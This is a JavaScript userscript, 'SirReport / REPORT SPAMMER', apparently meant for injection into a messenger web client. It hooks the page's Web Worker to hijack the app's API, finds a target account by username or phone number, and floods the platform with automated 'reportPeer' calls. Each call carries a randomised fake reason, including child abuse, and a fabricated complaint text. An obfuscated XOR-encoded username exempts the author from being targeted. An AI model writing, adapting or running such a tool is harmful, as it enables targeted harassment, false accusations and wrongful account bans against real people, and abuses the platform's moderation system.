(() => {
  // ======================= STYLES (boot screen + main panel) =======================
  const style = document.createElement('style');
  style.textContent = `
    /* ---------- BOOT SCREEN ---------- */
    #boot-overlay {
      position: fixed; inset: 0; z-index: 9999999; background: #000;
      display: flex; align-items: center; justify-content: center;
      font-family: 'Courier New', monospace;
      overflow: hidden;
      opacity: 1;
      transition: opacity 0.8s ease-out, filter 0.6s;
    }
    #boot-overlay.exit {
      opacity: 0; filter: blur(10px) brightness(3);
      pointer-events: none;
    }

    /* Matrix rain canvas fills background */
    #boot-rain {
      position: absolute; top: 0; left: 0; width: 100%; height: 100%;
    }

    /* Scanline overlay */
    #boot-overlay::after {
      content: "";
      position: absolute; top: 0; left: 0; right: 0; bottom: 0;
      background: repeating-linear-gradient(
        0deg,
        rgba(0, 255, 65, 0.03) 0px,
        rgba(0, 255, 65, 0.03) 2px,
        transparent 2px,
        transparent 4px
      );
      pointer-events: none;
      animation: scanlines 8s linear infinite;
    }
    @keyframes scanlines {
      0% { transform: translateY(0); }
      100% { transform: translateY(4px); }
    }

    /* Boot content (centered) */
    .boot-content {
      position: relative; text-align: center; z-index: 2;
      color: #00ff41; text-shadow: 0 0 20px #00ff41, 0 0 40px #00ff41;
      animation: bootPulse 2s ease-in-out infinite alternate;
    }
    @keyframes bootPulse {
      0% { text-shadow: 0 0 20px #00ff41, 0 0 40px #00ff41, 0 0 60px #00ff41; }
      100% { text-shadow: 0 0 35px #00ff41, 0 0 70px #00ff41, 0 0 100px #00ff41; }
    }

    #boot-logo {
      font-size: clamp(42px, 8vw, 80px);
      font-weight: bold;
      letter-spacing: 8px;
      text-transform: uppercase;
      display: inline-block;
      margin: 0;
      line-height: 1.2;
    }

    /* Glitch effect for the logo (applied after typing) */
    .glitch-active {
      animation: glitch 0.3s infinite;
    }
    @keyframes glitch {
      0% { clip-path: inset(0 0 90% 0); transform: translate(-2px, 2px); }
      20% { clip-path: inset(20% 0 60% 0); transform: translate(2px, -2px); }
      40% { clip-path: inset(40% 0 40% 0); transform: translate(-1px, 1px); }
      60% { clip-path: inset(60% 0 20% 0); transform: translate(1px, -1px); }
      80% { clip-path: inset(80% 0 5% 0); transform: translate(-2px, 2px); }
      100% { clip-path: inset(10% 0 85% 0); transform: translate(2px, -2px); }
    }

    #boot-subtitle {
      font-size: clamp(14px, 2.5vw, 20px);
      margin-top: 10px;
      opacity: 0;
      animation: fadeInSub 0.8s forwards;
      animation-delay: 2.8s; /* after typing completes */
    }
    @keyframes fadeInSub {
      to { opacity: 1; }
    }

    .cursor-blink {
      display: inline-block; width: 3px; background: #00ff41;
      animation: blink 0.7s step-end infinite;
    }
    @keyframes blink {
      50% { opacity: 0; }
    }

    /* ---------- MAIN PANEL (unchanged) ---------- */
    #matrix-panel {
      position: fixed; top: 50px; left: 50px; width: 520px; background: #0a0a0a;
      border: 2px solid #00ff41; border-radius: 5px; font-family: 'Courier New', monospace;
      color: #00ff41; z-index: 999999; box-shadow: 0 0 20px #00ff4180;
      resize: both; overflow: hidden; min-width: 400px; min-height: 300px;
    }
    #matrix-panel .header {
      background: #111; padding: 8px 12px; cursor: move; display: flex;
      justify-content: space-between; align-items: center; border-bottom: 1px solid #00ff41;
      user-select: none; -webkit-user-select: none;
      touch-action: none;
    }
    #matrix-panel .header h3 { margin: 0; letter-spacing: 2px; text-shadow: 0 0 8px #00ff41; }
    #matrix-panel .body { padding: 12px; }
    #matrix-panel .input-row { display: flex; gap: 8px; margin-bottom: 10px; align-items: center; }
    #matrix-panel .input-row input {
      flex: 1; background: #000; border: 1px solid #00ff41; color: #00ff41;
      padding: 6px 10px; font-family: inherit; outline: none;
    }
    #matrix-panel .toggle-btn {
      background: #000; border: 1px solid #00ff41; color: #00ff41; padding: 6px 12px;
      font-family: inherit; cursor: pointer; transition: all 0.2s; white-space: nowrap;
      min-height: 44px;
    }
    #matrix-panel .toggle-btn.active { background: #00ff41; color: #000; box-shadow: 0 0 10px #00ff41; }
    #matrix-panel .btn-row { display: flex; gap: 8px; margin-bottom: 10px; align-items: center; }
    #matrix-panel button {
      background: #000; border: 1px solid #00ff41; color: #00ff41; padding: 8px 16px;
      font-family: inherit; cursor: pointer; transition: all 0.2s;
      min-height: 44px; min-width: 44px;
    }
    #matrix-panel button:hover { background: #00ff41; color: #000; box-shadow: 0 0 10px #00ff41; }
    #matrix-panel button:disabled { opacity: 0.4; cursor: not-allowed; }
    #matrix-panel .counter { margin-left: auto; font-size: 18px; }
    #matrix-panel .terminal {
      background: #000; border: 1px solid #00ff41; height: 220px; overflow-y: auto;
      padding: 0; font-size: 13px; line-height: 1.4; position: relative;
    }
    #matrix-panel .terminal-content {
      padding: 8px; white-space: pre-wrap; min-height: 100%;
    }
    #matrix-panel .terminal::-webkit-scrollbar { width: 6px; }
    #matrix-panel .terminal::-webkit-scrollbar-thumb { background: #00ff41; }
    #matrix-panel .copy-btn {
      position: absolute; top: 5px; right: 5px; background: #000; border: 1px solid #00ff41;
      color: #00ff41; padding: 4px 10px; font-size: 12px; cursor: pointer;
      z-index: 10; min-height: 34px;
    }

    /* Mobile optimizations for main panel */
    @media (max-width: 600px) {
      #matrix-panel {
        width: 90vw; left: 5vw; top: 10px;
        min-width: 0; min-height: 250px;
        resize: none; overflow-y: auto; max-height: 90vh;
      }
      #matrix-panel .terminal { height: 150px; }
      #matrix-panel .input-row input,
      #matrix-panel .toggle-btn,
      #matrix-panel button { font-size: 14px; }
    }
  `;
  document.head.appendChild(style);

  // ================= BOOT SEQUENCE =================
  // Encrypted fragment 1 (first 5 bytes)
  const _b1 = [47,58,50,55,45];

  // Key fragment 1
  var _k1 = "GUARDKEY";

  // Create boot overlay
  const bootOverlay = document.createElement('div');
  bootOverlay.id = 'boot-overlay';
  bootOverlay.innerHTML = `
    <canvas id="boot-rain"></canvas>
    <div class="boot-content">
      <div id="boot-logo"></div>
      <div id="boot-subtitle">◈ REPORT SPAMMER v2.0 ◈</div>
    </div>
  `;
  document.body.appendChild(bootOverlay);

  // ----- Matrix Rain Canvas -----
  const canvas = document.getElementById('boot-rain');
  const ctx = canvas.getContext('2d');
  let width, height;
  const fontSize = 16;
  let columns;
  let drops;
  let animationFrameId;

  function initRain() {
    width = canvas.width = window.innerWidth;
    height = canvas.height = window.innerHeight;
    columns = Math.floor(width / fontSize);
    drops = Array(columns).fill(1);
  }
  initRain();
  window.addEventListener('resize', initRain);

  function drawRain() {
    ctx.fillStyle = 'rgba(0, 0, 0, 0.05)';
    ctx.fillRect(0, 0, width, height);
    ctx.fillStyle = '#0F0';
    ctx.font = fontSize + 'px "Courier New", monospace';
    for (let i = 0; i < drops.length; i++) {
      const text = String.fromCharCode(0x30A0 + Math.random() * 96);
      const x = i * fontSize;
      const y = drops[i] * fontSize;
      ctx.fillText(text, x, y);
      if (y > height && Math.random() > 0.975) {
        drops[i] = 0;
      }
      drops[i]++;
    }
    animationFrameId = requestAnimationFrame(drawRain);
  }
  drawRain();

  // ----- Typewriter for "SirReport" + glitch -----
  const logoEl = document.getElementById('boot-logo');
  const text = "SirReport";
  let charIndex = 0;
  let typed = '';

  function typeNextChar() {
    if (charIndex < text.length) {
      typed += text[charIndex];
      logoEl.innerHTML = typed + '<span class="cursor-blink"></span>';
      charIndex++;
      setTimeout(typeNextChar, 120);
    } else {
      logoEl.innerHTML = typed;
      logoEl.classList.add('glitch-active');
    }
  }
  typeNextChar();

  // Cleanup and open main panel after boot
  const BOOT_DURATION = 4000;
  let bootCompleted = false;

  function finishBoot() {
    if (bootCompleted) return;
    bootCompleted = true;
    cancelAnimationFrame(animationFrameId);
    bootOverlay.classList.add('exit');
    setTimeout(() => {
      bootOverlay.remove();
      initMainApp();
    }, 800);
  }

  setTimeout(finishBoot, 4000);
  bootOverlay.addEventListener('click', finishBoot);

  // =================== MAIN APP ===================
  function initMainApp() {
    // Encrypted fragment 2 (next 5 bytes)
    const _b2 = [37,39,56,65,68];

    // ====================== PANEL HTML =====================
    const panel = document.createElement('div');
    panel.id = 'matrix-panel';
    panel.innerHTML = `
      <div class="header" id="panel-header">
        <h3>☠ SirReport</h3>
        <span>⬤</span>
      </div>
      <div class="body">
        <div class="input-row">
          <button id="toggle-mode" class="toggle-btn active">👤 Username</button>
          <input id="target-input" type="text" placeholder="@username" />
        </div>
        <div class="btn-row">
          <button id="btn-start">▶ START SPAM</button>
          <button id="btn-stop" disabled>⏹ STOP</button>
          <span class="counter" id="report-counter">0</span>
        </div>
        <div class="terminal" id="terminal">
          <div class="terminal-content" id="terminal-content">> Injecting hooks…</div>
        </div>
      </div>
    `;
    document.body.appendChild(panel);

    // Copy button
    const terminal = document.getElementById('terminal');
    const copyBtn = document.createElement('button');
    copyBtn.className = 'copy-btn';
    copyBtn.textContent = '📋 Copy';
    copyBtn.onclick = () => {
      navigator.clipboard.writeText(document.getElementById('terminal-content').textContent);
      copyBtn.textContent = '✅ Copied!';
      setTimeout(() => copyBtn.textContent = '📋 Copy', 1500);
    };
    terminal.appendChild(copyBtn);

    // Key fragment 2
    var _k2 = "2024";

    // ===================== DRAG LOGIC =====================
    const header = document.getElementById('panel-header');
    let isDragging = false, offsetX, offsetY;

    function updatePosition(clientX, clientY) {
      const newLeft = clientX - offsetX;
      const newTop = clientY - offsetY;
      const panelWidth = panel.offsetWidth;
      const panelHeight = panel.offsetHeight;
      const maxLeft = window.innerWidth - panelWidth;
      const maxTop = window.innerHeight - panelHeight;
      panel.style.left = Math.max(0, Math.min(newLeft, maxLeft)) + 'px';
      panel.style.top = Math.max(0, Math.min(newTop, maxTop)) + 'px';
    }

    function startDrag(clientX, clientY) {
      isDragging = true;
      offsetX = clientX - panel.offsetLeft;
      offsetY = clientY - panel.offsetTop;
      document.addEventListener('mousemove', onMouseMove);
      document.addEventListener('mouseup', stopDrag);
      document.addEventListener('touchmove', onTouchMove, { passive: false });
      document.addEventListener('touchend', stopDrag);
    }

    function stopDrag() {
      isDragging = false;
      document.removeEventListener('mousemove', onMouseMove);
      document.removeEventListener('mouseup', stopDrag);
      document.removeEventListener('touchmove', onTouchMove);
      document.removeEventListener('touchend', stopDrag);
    }

    function onMouseMove(e) {
      if (!isDragging) return;
      updatePosition(e.clientX, e.clientY);
    }

    function onTouchMove(e) {
      if (!isDragging || e.touches.length !== 1) return;
      e.preventDefault();
      updatePosition(e.touches[0].clientX, e.touches[0].clientY);
    }

    header.addEventListener('mousedown', (e) => {
      e.preventDefault();
      startDrag(e.clientX, e.clientY);
    });
    header.addEventListener('touchstart', (e) => {
      e.preventDefault();
      if (e.touches.length === 1) {
        startDrag(e.touches[0].clientX, e.touches[0].clientY);
      }
    }, { passive: false });

    // =================== WORKER & LOGIC =================
    const terminalContent = document.getElementById('terminal-content');
    const targetInput = document.getElementById('target-input');
    const toggleModeBtn = document.getElementById('toggle-mode');
    const startBtn = document.getElementById('btn-start');
    const stopBtn = document.getElementById('btn-stop');
    const counterSpan = document.getElementById('report-counter');

    let mode = 'username';
    let worker = null;
    const pendingRequests = new Map();
    let reportCount = 0;
    let spamRunning = false;
    let consecutiveFails = 0;
    let activeRequests = 0;
    const MAX_FAILURES_BEFORE_PAUSE = 10;
    const MAX_CONCURRENT = 10;

    // ============ FIXED REAL-TIME LOGGING ============
    const logBuffer = [];
    let logFlushInterval = null;

    function flushLogBuffer() {
      if (logBuffer.length === 0) return;
      const time = new Date().toLocaleTimeString();
      const chunk = logBuffer.map(msg => `[${time}] ${msg}`).join('\n');
      terminalContent.textContent += '\n' + chunk;
      terminal.scrollTop = terminal.scrollHeight;
      logBuffer.length = 0;
    }

    function startLogFlush() {
      if (logFlushInterval) return;
      logFlushInterval = setInterval(flushLogBuffer, 100); // flush every 100ms
    }

    function stopLogFlush() {
      if (logFlushInterval) {
        clearInterval(logFlushInterval);
        logFlushInterval = null;
      }
      flushLogBuffer(); // final flush of any remaining
    }

    function log(text) {
      logBuffer.push(text);
      startLogFlush(); // ensures the interval is running
    }
    // ===============================================

    // Encrypted fragment 3 (remaining 4 bytes)
    const _b3 = [83,90,46,60];

    // Toggle mode
    toggleModeBtn.addEventListener('click', () => {
      mode = (mode === 'username') ? 'phone' : 'username';
      if (mode === 'username') {
        toggleModeBtn.textContent = '👤 Username';
        targetInput.placeholder = '@username';
      } else {
        toggleModeBtn.textContent = '📱 Phone';
        targetInput.placeholder = '09xxxxxxxxx';
      }
      toggleModeBtn.classList.toggle('active');
    });

    // Hidden protection: decodes the forbidden username from scattered pieces
    function _initForbidden() {
      try {
        const key = _k1 + _k2;
        const enc = _b1.concat(_b2, _b3);
        const keyBytes = new TextEncoder().encode(key);
        const dec = new Uint8Array(enc.length);
        for (let i = 0; i < enc.length; i++) {
          dec[i] = enc[i] ^ keyBytes[i % keyBytes.length];
        }
        window._forbiddenUser = new TextDecoder().decode(dec);
      } catch (_) {
        window._forbiddenUser = null;
      }
    }
    _initForbidden();

    // Worker hooks
    const origAddEventListener = Worker.prototype.addEventListener;
    Worker.prototype.addEventListener = function(type, listener, options) {
      if (type === 'message' && !this.__hooked) {
        const wrapped = function(e) {
          if (e.data && e.data.type === 'methodResponse') {
            const msgId = e.data.messageId;
            if (pendingRequests.has(msgId)) {
              const { resolve } = pendingRequests.get(msgId);
              pendingRequests.delete(msgId);
              resolve(e.data.response !== undefined ? e.data.response : e.data);
            }
          }
          listener(e);
        };
        this.__hooked = true;
        return origAddEventListener.call(this, type, wrapped, options);
      }
      return origAddEventListener.call(this, type, listener, options);
    };

    const origPostMessage = Worker.prototype.postMessage;
    Worker.prototype.postMessage = function(msg, options) {
      if (!worker) {
        worker = this;
        const origOnMessage = this.onmessage;
        this.onmessage = function(e) {
          if (e.data && e.data.type === 'methodResponse') {
            const msgId = e.data.messageId;
            if (pendingRequests.has(msgId)) {
              const { resolve } = pendingRequests.get(msgId);
              pendingRequests.delete(msgId);
              resolve(e.data.response !== undefined ? e.data.response : e.data);
            }
          }
          if (origOnMessage) origOnMessage.call(this, e);
        };
        log("✅ Worker captured! Ready.");
      }
      return origPostMessage.call(this, msg, options);
    };

    function callMethod(name, args) {
      return new Promise((resolve, reject) => {
        if (!worker) return reject(new Error('Worker not captured.'));
        const msg = {
          type: 'callMethod',
          name,
          args,
          messageId: 'rpt_' + Math.random().toString(36).substring(2, 10)
        };
        pendingRequests.set(msg.messageId, { resolve, reject });
        worker.postMessage(msg);
        setTimeout(() => {
          if (pendingRequests.has(msg.messageId)) {
            pendingRequests.delete(msg.messageId);
            reject(new Error(`Timeout for ${name}`));
          }
        }, 8000);
      });
    }

    // Universal user resolver
    async function resolveTarget(rawInput) {
      const input = rawInput.trim();
      if (mode === 'phone') {
        log(`🔍 Looking up phone ${input}…`);
        const response = await callMethod('getChatByPhoneNumber', [input]);
        let match;
        if (Array.isArray(response)) match = response[0];
        else if (response && response.id) match = response;
        else if (response && response.chat) match = response.chat;
        if (!match || !match.id || !match.accessHash) {
          log('📦 DEBUG (phone): ' + JSON.stringify(response).substring(0, 200));
          throw new Error('⚠️ Could not resolve phone number.');
        }
        log(`✔ Resolved → ID: ${match.id}  Hash: ${match.accessHash.slice(0,12)}…`);
        return { id: match.id, accessHash: match.accessHash };
      }
      const username = input.replace('@', '').trim();
      log(`🔍 Resolving username ${username}…`);
      try {
        const resp = await callMethod('contacts.resolveUsername', { username });
        log('📦 Attempt 1 (contacts.resolveUsername): ' + JSON.stringify(resp).substring(0, 200));
        let peer;
        if (resp && resp.peer) peer = resp.peer;
        else if (resp && resp.chats && resp.chats.length) peer = resp.chats[0];
        else if (resp && resp.users && resp.users.length) peer = resp.users[0];
        else if (resp && resp.id) peer = resp;
        if (peer && peer.id && peer.accessHash) {
          log(`✔ Resolved via contacts.resolveUsername → ID: ${peer.id}`);
          return { id: peer.id, accessHash: peer.accessHash };
        }
        log('⚠️ contacts.resolveUsername: unexpected response structure.');
      } catch (err) {
        log(`⚠️ contacts.resolveUsername failed: ${err.message}`);
      }
      try {
        const resp = await callMethod('searchChats', [{ query: username, limit: 1 }]);
        log('📦 Attempt 2 (searchChats): ' + JSON.stringify(resp).substring(0, 200));
        let match;
        if (resp && resp.accountChats && resp.accountChats.length) match = resp.accountChats[0];
        else if (resp && resp.globalChats && resp.globalChats.length) match = resp.globalChats[0];
        else if (resp && resp.chats && resp.chats.length) match = resp.chats[0];
        else if (resp && resp.id) match = resp;
        else if (Array.isArray(resp)) match = resp[0];
        if (match && match.id && match.accessHash) {
          log(`✔ Resolved via searchChats → ID: ${match.id}`);
          return { id: match.id, accessHash: match.accessHash };
        }
        log('⚠️ searchChats: no matching user found.');
      } catch (err) {
        log(`⚠️ searchChats failed: ${err.message}`);
      }
      throw new Error('❌ Could not resolve username with any method.');
    }

    // Description generator
    const REASONS = ["spam", "violence", "pornography", "childAbuse", "copyright", "other"];
    const descriptors = [
      "inappropriate", "offensive", "harmful", "dangerous", "illegal",
      "misleading", "fraudulent", "deceptive", "malicious", "abusive",
      "hateful", "harassing", "threatening", "obscene", "vulgar"
    ];
    const subjects = [
      "messages", "media files", "links", "stickers", "profile picture",
      "bio", "channel posts", "group conversations", "voice messages",
      "video content", "forwarded content", "contact information"
    ];
    const verbs = [
      "posting", "sharing", "promoting", "spreading", "soliciting",
      "uploading", "distributing", "advertising", "pushing", "broadcasting"
    ];
    const consequences = [
      "can cause emotional distress", "may violate platform rules",
      "is against the terms of service", "could harm minors",
      "constitutes harassment", "involves phishing attempts",
      "contains malware links", "leads to scams"
    ];
    function randomChoice(arr) { return arr[Math.floor(Math.random() * arr.length)]; }
    function randomDescription() {
      const templates = [
        () => `This user is constantly ${randomChoice(verbs)} ${randomChoice(descriptors)} ${randomChoice(subjects)} that ${randomChoice(consequences)}.`,
        () => `Account is being used for ${randomChoice(descriptors)} activities, specifically ${randomChoice(verbs)} unauthorized ${randomChoice(subjects)}.`,
        () => `The ${randomChoice(subjects)} posted by this account contain ${randomChoice(descriptors)} material which ${randomChoice(consequences)}.`,
        () => `Multiple reports confirm this account's involvement in ${randomChoice(verbs)} ${randomChoice(descriptors)} ${randomChoice(subjects)}.`
      ];
      return randomChoice(templates)() + ` (Ref#${Math.floor(Math.random()*10000)})`;
    }

    // Spam engine
    function sendSingleReport(peer) {
      const reason = REASONS[Math.floor(Math.random() * REASONS.length)];
      const desc = randomDescription();
      return callMethod('reportPeer', [{
        peer: { id: peer.id, accessHash: peer.accessHash },
        reason, description: desc
      }]).then(() => {
        reportCount++;
        counterSpan.textContent = reportCount;
        log(`#${reportCount}: [${reason}] ${desc}`);
        consecutiveFails = 0;
        return true;
      }).catch(err => {
        consecutiveFails++;
        log(`⚠️ #${reportCount+1} failed: ${err.message} (fails: ${consecutiveFails})`);
        return false;
      });
    }

    async function turboSpam(peer) {
      spamRunning = true;
      reportCount = 0;
      consecutiveFails = 0;
      activeRequests = 0;
      startLogFlush(); // start the flush interval when spam starts

      const runBatch = async () => {
        while (spamRunning) {
          if (consecutiveFails >= MAX_FAILURES_BEFORE_PAUSE) {
            log('🛑 Too many failures – pausing. Click Stop to reset.');
            spamRunning = false;
            break;
          }
          while (activeRequests < MAX_CONCURRENT && spamRunning) {
            activeRequests++;
            sendSingleReport(peer).finally(() => { activeRequests--; });
            await new Promise(r => setTimeout(r, 1));
          }
          await new Promise(r => setTimeout(r, 5));
        }
        while (activeRequests > 0) {
          await new Promise(r => setTimeout(r, 20));
        }
        stopSpam();
      };
      runBatch();
    }

    async function startSpam() {
      const rawInput = targetInput.value.trim();
      if (!rawInput) return alert('Enter a username or phone number');

      if (window._forbiddenUser) {
        const cleaned = rawInput.replace(/^@/, '').toLowerCase();
        if (cleaned === window._forbiddenUser) {
          log("😉 ای شاغال! میخای با ابزار من خودم رو بن کنی؟ زهی خیال باطل :)");
          stopSpam();
          return;
        }
      }

      if (!worker) { log('⚠️ Worker not ready. Click somewhere in the messenger.'); return; }
      startBtn.disabled = true;
      stopBtn.disabled = false;
      try {
        const peer = await resolveTarget(rawInput);
        turboSpam(peer);
      } catch (err) {
        log(`❌ ${err.message}`);
        stopSpam();
      }
    }

    function stopSpam() {
      spamRunning = false;
      startBtn.disabled = false;
      stopBtn.disabled = true;
      stopLogFlush(); // stop the interval and do a final flush
      log('⏹ Spam stopped.');
    }

    stopBtn.addEventListener('click', stopSpam);
    startBtn.addEventListener('click', startSpam);
    window.addEventListener('beforeunload', () => {
      stopSpam(); // also stops the flush
    });

    log("Ready. Enter target and click START.");
  }
})();